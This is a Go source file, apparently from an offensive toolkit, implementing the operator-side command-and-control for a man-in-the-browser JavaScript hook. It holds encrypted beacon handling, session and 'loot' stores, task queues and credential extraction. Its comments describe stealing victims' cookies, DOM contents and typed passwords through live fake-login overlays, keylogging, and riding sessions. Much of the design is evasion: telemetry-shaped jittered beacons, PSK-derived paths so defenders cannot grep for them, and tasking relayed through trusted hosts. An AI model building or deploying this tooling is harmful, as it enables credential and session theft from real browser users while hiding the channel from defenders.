// Package browserhook is an operator-side man-in-the-browser channel: a small
// JavaScript hook that runs in a victim's browser, a victim-facing listener that
// tasks it, and the loot store behind both (T1185 Browser Session Hijacking,
// T1059.007 JavaScript, T1539 Steal Web Session Cookie).
//
// CLEAN-ROOM. This is a reimplementation of the *functionality* of BeEF-style
// browser hooking and of Arcanum's WRAITH (Apache-2.0) — the ideas are public
// tradecraft, no code is ported, vendored or copied, and no Node runtime is
// introduced. Three of WRAITH's choices were deliberately NOT reproduced:
//
//  1. Its screenshot module loads html2canvas from cdnjs into the victim page.
//     That is a network IOC originating from the compromised page and it simply
//     fails under a strict CSP, so there is no screenshot module here. The DOM
//     capture carries the same evidence without a third-party fetch.
//  2. Its operator console loads Google Fonts, i.e. the operator's browser phones
//     Google while logging in to the C2. Everything here renders in the existing
//     console, which uses system font stacks and loads nothing remote.
//  3. Its fake-login overlays (three brands) are not ported: this repo already has
//     29 lure skins with a WYSIWYG designer, 8 locales, BITB and ClickFix. The
//     hook can *deploy* one of those; it does not carry a second, narrower set.
//
// OPERATOR-SIDE ONLY. Like pkg/teamsphish, this is never imported by the rascal
// and dispatches nothing to a peer — the victim is a browser, not a mesh node.
// TestRascalDoesNotImportOperatorOnlyPackages enforces that.
//
// TRANSPORT, AND WHY IT IS NOT A WEBSOCKET. BeEF and WRAITH keep a WebSocket open
// to the operator. That is simple and gives server push, but a long-lived WS from
// a compromised page to an unfamiliar origin is a distinctive, durable artefact.
// This hook instead does periodic POSTs with jitter, where ONE request carries
// both directions (results up, tasks down), which is shaped like ordinary
// application telemetry. The honest cost is latency: a task waits up to one beacon
// interval, and there is no server push.
//
// That choice is also what makes the LoTS split possible — see hookjs.go. In
// `lots` mode tasking is POLLED from a CORS-enabled trusted host and results go
// out with `mode: 'no-cors'`, which needs no CORS at all but means the browser
// cannot read the response, so delivery is unacknowledged and best-effort.
//
// SEALING, AND ITS HONEST LIMIT. Traffic is AES-256-GCM under a key derived from
// the mesh PSK (`keyderiv.Key32(psk, "browserhook")`). The derivation is argon2id
// + HKDF, which a browser cannot practically recompute, so the DERIVED key is
// baked into the hook. Consequence, stated plainly: anyone who retrieves the hook
// payload has the channel key and can decrypt that channel. The sealing protects
// the traffic from a NETWORK observer, not from someone who reads the payload —
// and because derivation is one-way, a captured hook does not reveal the PSK or
// any other channel's key. WRAITH does not encrypt its channel at all, so this is
// strictly better, but it is not a secret-keeping mechanism.
package browserhook

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"strings"
	"sync"
	"time"

	"internal/sync-mesh/pkg/keyderiv"

	"golang.org/x/crypto/chacha20poly1305"
)

// keyLabel is the domain separator for this channel's key. Distinct from the
// dead-drop, LoTS and obfs labels so the keys are mutually non-substitutable.
const keyLabel = "browserhook"

// ErrNoPSK is returned when the channel is built without a PSK. There is
// deliberately NO unsealed fallback: an unsealed hook channel would put the
// victim's cookies and DOM on the wire in cleartext, and a fixed path would be a
// static cross-deployment IOC. Without a PSK the listener refuses to start.
var ErrNoPSK = errors.New("browserhook: a PSK is required (no unsealed fallback)")

// Techniques / RestGaps mirror the honesty surface of the other initial-access
// modules (webweapon, xlsxweapon, teamsphish).
func Techniques() []string {
	return []string{"T1185", "T1059.007", "T1539"}
}

func RestGaps() []string {
	return []string{
		"An overlay renders a LIVE form — real inputs the victim can type into — while the same lure rendered as a landing page keeps its fields inert on purpose. The live path exists only because the hook is there to read what is typed; a label outside the eight declared password words renders unmasked, which would show the victim their own secret in clear.",
		"The `overlay` module harvests WHAT THE USER TYPES. It does not capture a session and it does NOT beat MFA — that is the whole reason the industry moved to origin-bound auth (FIDO2/WebAuthn/passkeys). A credential from here is a static secret; `mirror` is the one that rides a live session.",
		"An overlay is rendered into the page the victim is ALREADY on, so the address bar still shows the real URL. That is a tell, and it is the opposite trade from BITB (a fake window with a fake URL on a page the operator controls). Pick by which half of the illusion matters.",
		"The overlay lives in a SHADOW ROOT so the host page's CSS cannot bleed into it — but a strict `style-src` without 'unsafe-inline' blocks its inline styles, leaving an unstyled form. Reported rather than hidden.",
		"The hook must already be executing in the page — this is POST-exploitation of an XSS, a page the operator controls, or a malicious extension/injection. It does not find or exploit the XSS for you.",
		"The channel key is baked into the hook payload (a browser cannot recompute argon2id), so anyone who retrieves the payload can decrypt that channel's traffic. The sealing defeats a network observer, not payload recovery. Derivation is one-way, so a captured hook does not expose the PSK.",
		"HttpOnly cookies are never readable — that is the point of HttpOnly. `mirror` exists because of it: it rides the session instead of stealing the cookie.",
		"The Same-Origin Policy holds. `mirror` reaches exactly what the victim's origin reaches, no more. A cross-origin read fails, and that failure is reported rather than hidden.",
		"No screenshot module. The usual approach injects html2canvas from a public CDN, which is a network IOC from the compromised page and fails under a strict CSP; the DOM capture carries the same evidence without a third-party fetch.",
		"Periodic polling, not server push: a task waits up to one beacon interval. In `lots` mode results are sent with mode:'no-cors', so the browser cannot read the response and delivery is UNACKNOWLEDGED — the hook retries by sequence number, duplicates are possible.",
		"`lots` mode makes TWO requests per beat (a write to the sink, a read from the trusted host) where `xhr` makes one. The write happens on every beat even with nothing to report, because a hook that only speaks when it has loot can never be discovered — and it cannot be tasked before the operator has its session id.",
		"BACKGROUND-TIMER THROTTLING changes the effective beacon interval. The loop is a setTimeout chain, and Chrome throttles timers in a page it considers hidden — a background tab is clamped, and after a few minutes intensively so (roughly once a minute). A victim who switches tabs does not go away, they go SLOW. The browser-E2E disables throttling with --disable-background-timer-throttling so it measures the hook rather than Chrome's power management; a real engagement does not get that flag.",
		"The hook dies with the tab. It survives same-document navigation (it re-attaches on load) but not a closed tab, and it has no persistence — a browser hook is not an implant.",
		"A strict CSP (`script-src` without the hook's origin, or `connect-src` without the beacon host) blocks delivery or the channel outright. Reported honestly at hook time rather than failing silently.",
		"NO browser permission is requested or needed: the hook touches no permission-gated API — no notifications, clipboard, geolocation, camera, microphone or persistent storage — so the victim sees no prompt. The only thing it needs is that JavaScript is running in the page.",
		"It no longer needs a SECURE CONTEXT. crypto.subtle exists only on HTTPS/localhost, so on a plain http:// page the hook used to make zero requests and report nothing, forever. It now falls back to ChaCha20-Poly1305 implemented in the payload (RFC 8439, KAT-verified against the Go side in both directions) and declares the suite in the envelope so the listener answers in kind. Cost: ~1.9 KB of payload, and that fallback is not constant-time.",
		"MIXED CONTENT is a hard requirement, not a preference: an https:// page will NOT load an http:// script. For an HTTPS target the hook URL must be HTTPS too, which means fronting the listener with a TLS redirector — the listener itself speaks plain HTTP on purpose, so it needs no certificate and no privileged port.",
		"The listener needs NO elevated privilege on the operator host: any port above 1024, no filesystem writes (loot is memory-only and is discarded on stop), and no access to the engagement store. A port below 1024 would need root or CAP_NET_BIND_SERVICE — use a redirector instead.",
		"In a sandboxed iframe (`sandbox` without allow-same-origin) localStorage/sessionStorage THROW and document.cookie is empty. Those modules then return their error rather than an empty result, so the operator can tell \"blocked\" from \"nothing there\".",
	}
}

// ── sealing ──────────────────────────────────────────────────────────────────

// Suite identifies which AEAD sealed a message. It is the first byte of every
// envelope, because the hook does not always get to choose.
//
// WHY TWO SUITES. WebCrypto (crypto.subtle) is available ONLY in a secure context
// — HTTPS or localhost. On a plain http:// page, which is still what a great many
// internal applications are, `crypto.subtle` is undefined. Before this, the hook
// threw on its first seal, the loop swallowed it, and the result was a hook that
// made ZERO requests and reported nothing, forever — measured, not assumed.
//
// So AES-GCM is used where WebCrypto exists, and ChaCha20-Poly1305 — implemented
// in the payload, because it needs no platform support — where it does not. Both
// are standard AEADs; the fallback is not hand-rolled crypto but RFC 8439,
// KAT-verified against the Go implementation in both directions.
type Suite byte

const (
	// SuiteAESGCM is used when the page is a secure context. 12-byte nonce.
	SuiteAESGCM Suite = 1
	// SuiteChaCha20Poly1305 is the in-payload fallback for an insecure context.
	// 12-byte nonce, so the envelope layout is identical.
	SuiteChaCha20Poly1305 Suite = 2
)

func (s Suite) String() string {
	switch s {
	case SuiteAESGCM:
		return "AES-256-GCM"
	case SuiteChaCha20Poly1305:
		return "ChaCha20-Poly1305"
	}
	return fmt.Sprintf("unknown(%d)", byte(s))
}

// Sealer seals and opens hook messages under a PSK-derived key. It accepts EITHER
// suite on open — the hook picks based on what its page offers and says which it
// used — and seals with AES-GCM, because the operator end always has both.
type Sealer struct {
	key    [32]byte
	gcm    cipher.AEAD
	chacha cipher.AEAD
}

func NewSealer(psk string) (*Sealer, error) {
	if psk == "" {
		return nil, ErrNoPSK
	}
	k := keyderiv.Key32(psk, keyLabel)
	block, err := aes.NewCipher(k[:])
	if err != nil {
		return nil, err
	}
	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return nil, err
	}
	// The SAME key for both suites. That is safe here because a message carries
	// exactly one suite and the two are independent constructions; it is not a
	// general-purpose pattern, and it is noted so nobody copies it as one.
	cc, err := chacha20poly1305.New(k[:])
	if err != nil {
		return nil, err
	}
	return &Sealer{key: k, gcm: gcm, chacha: cc}, nil
}

func (s *Sealer) aeadFor(su Suite) (cipher.AEAD, error) {
	switch su {
	case SuiteAESGCM:
		return s.gcm, nil
	case SuiteChaCha20Poly1305:
		return s.chacha, nil
	}
	return nil, fmt.Errorf("browserhook: unknown cipher suite %d", byte(su))
}

// KeyHex is the derived key as hex, for baking into the hook payload. Exported
// because the payload needs it; see the package doc for what that costs.
func (s *Sealer) KeyHex() string { return hex.EncodeToString(s.key[:]) }

// Seal returns base64(suite || nonce || ciphertext). Standard base64 so the
// browser's atob/btoa handle it without a custom alphabet. The operator end always
// seals with AES-GCM; only the hook ever needs the fallback.
func (s *Sealer) Seal(plaintext []byte) (string, error) {
	return s.SealWith(SuiteAESGCM, plaintext)
}

// SealWith is Seal for a named suite, used by the cross-suite tests and by any
// caller that has to match what a specific hook can open.
func (s *Sealer) SealWith(su Suite, plaintext []byte) (string, error) {
	aed, err := s.aeadFor(su)
	if err != nil {
		return "", err
	}
	nonce := make([]byte, aed.NonceSize())
	if _, err := rand.Read(nonce); err != nil {
		return "", err
	}
	out := make([]byte, 0, 1+len(nonce)+len(plaintext)+aed.Overhead())
	out = append(out, byte(su))
	out = append(out, nonce...)
	out = aed.Seal(out, nonce, plaintext, nil)
	return base64.StdEncoding.EncodeToString(out), nil
}

// Open reverses Seal for either suite. A foreign or tampered token is an error,
// never a partial result: this data is driven straight into the operator's console.
func (s *Sealer) Open(token string) ([]byte, error) {
	raw, err := base64.StdEncoding.DecodeString(token)
	if err != nil {
		return nil, fmt.Errorf("browserhook: bad base64: %w", err)
	}
	if len(raw) < 1 {
		return nil, errors.New("browserhook: empty message")
	}
	aed, err := s.aeadFor(Suite(raw[0]))
	if err != nil {
		// A scanner's random bytes land here most of the time, so the message names
		// the suite byte rather than implying the key is wrong.
		return nil, err
	}
	raw = raw[1:]
	ns := aed.NonceSize()
	if len(raw) < ns+aed.Overhead() {
		return nil, errors.New("browserhook: message too short")
	}
	plain, err := aed.Open(nil, raw[:ns], raw[ns:], nil)
	if err != nil {
		return nil, errors.New("browserhook: decryption failed (wrong PSK, or foreign traffic)")
	}
	return plain, nil
}

// SealJSON / OpenJSON are the wire helpers used by both ends.
func (s *Sealer) SealJSON(v any) (string, error) {
	return s.SealWithJSON(SuiteAESGCM, v)
}

// SealWithJSON seals v under a named suite — used to answer a hook in the suite it
// can actually open.
func (s *Sealer) SealWithJSON(su Suite, v any) (string, error) {
	b, err := json.Marshal(v)
	if err != nil {
		return "", err
	}
	return s.SealWith(su, b)
}

func (s *Sealer) OpenJSON(token string, v any) error {
	_, err := s.OpenJSONSuite(token, v)
	return err
}

// OpenJSONSuite also reports the suite the sender used. The listener needs it: a hook
// on an insecure origin cannot open an AES-GCM reply, so a task must go back under
// the same suite the beacon arrived with. Replying with the wrong one would be a
// silent one-way channel — loot arrives, tasks never run.
func (s *Sealer) OpenJSONSuite(token string, v any) (Suite, error) {
	raw, err := base64.StdEncoding.DecodeString(token)
	if err != nil || len(raw) == 0 {
		return 0, fmt.Errorf("browserhook: bad envelope")
	}
	b, err := s.Open(token)
	if err != nil {
		return 0, err
	}
	return Suite(raw[0]), json.Unmarshal(b, v)
}

// ── PSK-derived paths ────────────────────────────────────────────────────────

// Paths are the listener's endpoints, derived from the PSK so there is no
// constant path for a defender to grep across deployments — the same rule
// pkg/lots applies to its markers, with no static fallback.
type Paths struct {
	Hook   string // GET: the hook payload
	Beacon string // POST: results up, tasks down
}

func PathsFor(psk string) Paths {
	return Paths{
		Hook:   "/" + keyderiv.IDHex(psk, "browserhook-path-hook", 10) + ".js",
		Beacon: "/" + keyderiv.IDHex(psk, "browserhook-path-beacon", 10),
	}
}

// ── sessions, tasks, loot ────────────────────────────────────────────────────

// Task is one unit of work for a hooked browser.
type Task struct {
	ID     string `json:"id"`
	Module string `json:"m"`
	Arg    string `json:"a,omitempty"`
	// Payload carries bulk data the module needs — currently the rendered overlay
	// markup. It is a separate field rather than more Arg, because Arg is echoed into
	// the activity feed and a 20 KB lure fragment is not a log line.
	Payload string `json:"p,omitempty"`
}

// Result is what comes back. Err is populated instead of Data when the module
// failed in the page — a blocked canvas, a cross-origin fetch, a CSP refusal —
// and those failures are kept rather than dropped, because they are the finding.
type Result struct {
	TaskID string          `json:"id"`
	Module string          `json:"m"`
	Data   json.RawMessage `json:"d,omitempty"`
	Err    string          `json:"e,omitempty"`
	At     time.Time       `json:"-"`
}

// Session is one hooked browser.
type Session struct {
	ID        string `json:"id"`
	Origin    string `json:"origin"`
	URL       string `json:"url"`
	Referrer  string `json:"referrer,omitempty"`
	UserAgent string `json:"ua"`
	RemoteIP  string `json:"ip"`
	// Fingerprint fields the hook reports on every beacon. Title and CookieCount
	// change as the victim navigates; Lang/Platform/Screen do not, and are resent
	// only because splitting the envelope into static and dynamic halves would buy a
	// few bytes for real complexity.
	Title       string    `json:"title,omitempty"`
	Lang        string    `json:"lang,omitempty"`
	Platform    string    `json:"platform,omitempty"`
	Screen      string    `json:"screen,omitempty"`
	CookieCount int       `json:"cookies"`
	FirstSeen   time.Time `json:"first_seen"`
	LastSeen    time.Time `json:"last_seen"`
	// Suite is what this browser can open. An insecure-context page has no
	// crypto.subtle, so it speaks ChaCha20-Poly1305 and must be answered in kind.
	Suite Suite `json:"suite"`

	mu      sync.Mutex
	pending []Task
	results []Result
	nextSeq int
}

// Alive reports whether the browser beaconed within ttl. A hook dies with its
// tab and says nothing on the way out, so liveness is inferred, not announced.
func (s *Session) Alive(ttl time.Duration) bool {
	s.mu.Lock()
	defer s.mu.Unlock()
	return time.Since(s.LastSeen) < ttl
}

func (s *Session) enqueue(module, arg string) Task { return s.enqueueWith(module, arg, "") }

func (s *Session) enqueueWith(module, arg, payload string) Task {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.nextSeq++
	t := Task{ID: fmt.Sprintf("%s-%d", s.ID[:6], s.nextSeq), Module: module, Arg: arg, Payload: payload}
	s.pending = append(s.pending, t)
	return t
}

// Credentials returns only the results an overlay produced. Separated from the rest of
// the loot because they are the one kind an operator reports on, and because mixing a
// typed password into a 400 KB DOM dump makes it easy to miss.
func (s *Session) Credentials() []Result {
	s.mu.Lock()
	defer s.mu.Unlock()
	var out []Result
	for _, r := range s.results {
		if r.Module == "creds" && r.Err == "" {
			out = append(out, r)
		}
	}
	return out
}

func (s *Session) drainTasks() []Task {
	s.mu.Lock()
	defer s.mu.Unlock()
	out := s.pending
	s.pending = nil
	return out
}

func (s *Session) addResults(rs []Result) {
	s.mu.Lock()
	defer s.mu.Unlock()
	now := time.Now()
	for _, r := range rs {
		r.At = now
		s.results = append(s.results, r)
	}
	// Bound the per-session history so a chatty keylogger cannot grow without
	// limit in a long engagement. The operator pulls loot as it arrives.
	const maxResults = 500
	if len(s.results) > maxResults {
		s.results = s.results[len(s.results)-maxResults:]
	}
}

// Results returns a copy of the collected loot.
func (s *Session) Results() []Result {
	s.mu.Lock()
	defer s.mu.Unlock()
	return append([]Result(nil), s.results...)
}

// Event is one line of the activity feed. The feed exists because a roster shows
// STATE and an operator also needs the SEQUENCE — "it hooked, then I dispatched
// capture, then capture came back" is the thing you read during an engagement.
type Event struct {
	At      time.Time `json:"-"`
	AgoMS   int64     `json:"ago_ms"`
	Session string    `json:"session"`
	Kind    string    `json:"kind"` // hooked | task | result | error
	Text    string    `json:"text"`
}

// describeUA names the browser and OS behind a User-Agent. A pure function of
// the string, so both the live Session and a SessionView snapshot can use it
// without either of them reaching into the other's locking.
func describeUA(ua string) string {
	browser := "unknown"
	switch {
	case strings.Contains(ua, "Edg/"):
		browser = "Edge"
	case strings.Contains(ua, "OPR/"), strings.Contains(ua, "Opera"):
		browser = "Opera"
	case strings.Contains(ua, "Firefox/"):
		browser = "Firefox"
	case strings.Contains(ua, "Chrome/"):
		browser = "Chrome"
	case strings.Contains(ua, "Safari/"):
		browser = "Safari"
	}
	os := "unknown"
	switch {
	case strings.Contains(ua, "Windows NT 10"):
		os = "Windows 10/11"
	case strings.Contains(ua, "Windows"):
		os = "Windows"
	case strings.Contains(ua, "Android"):
		os = "Android"
	case strings.Contains(ua, "iPhone"), strings.Contains(ua, "iPad"):
		os = "iOS"
	case strings.Contains(ua, "Mac OS X"), strings.Contains(ua, "Macintosh"):
		os = "macOS"
	case strings.Contains(ua, "CrOS"):
		os = "ChromeOS"
	case strings.Contains(ua, "Linux"):
		os = "Linux"
	}
	return browser + " / " + os
}

// Describe returns a short browser/OS label derived from the user agent.
//
// HONEST: this is a HEURISTIC over a string the client controls. A hook can claim any
// user agent, and a privacy build may freeze or lie about it. It is a convenience for
// the roster, never evidence — the full UA is always carried alongside it.
func (s *Session) Describe() string {
	s.mu.Lock()
	ua := s.UserAgent
	s.mu.Unlock()
	return describeUA(ua)
}

// suiteOf is the suite to answer this session with, defaulting to AES-GCM for a
// session that has not beaconed yet.
func (s *Session) suiteOf() Suite {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.Suite == 0 {
		return SuiteAESGCM
	}
	return s.Suite
}

// PendingCount is for the status readout.
func (s *Session) PendingCount() int {
	s.mu.Lock()
	defer s.mu.Unlock()
	return len(s.pending)
}

// markerFor derives the bracketed marker pair used to wrap a sealed task blob on
// a trusted host. Same label convention as pkg/lots and the LoTS dead-drop, so a
// deployment's markers are consistent across channels and there is no fixed
// literal for a defender to grep trusted-site content for.
func markerFor(psk string) (open, close string) {
	return keyderiv.Marker(psk, "browserhook-marker")
}

// b64Decode / b64Encode are the envelope's base64, exported within the package for
// the tests that need to inspect or mutate the suite byte.
func b64Decode(s string) ([]byte, error) { return base64.StdEncoding.DecodeString(s) }
func b64Encode(b []byte) string          { return base64.StdEncoding.EncodeToString(b) }

// SessionForTest builds a Session carrying only a user agent, for testing Describe
// from another package without exporting the whole struct's internals.
func SessionForTest(ua string) *Session { return &Session{UserAgent: ua} }
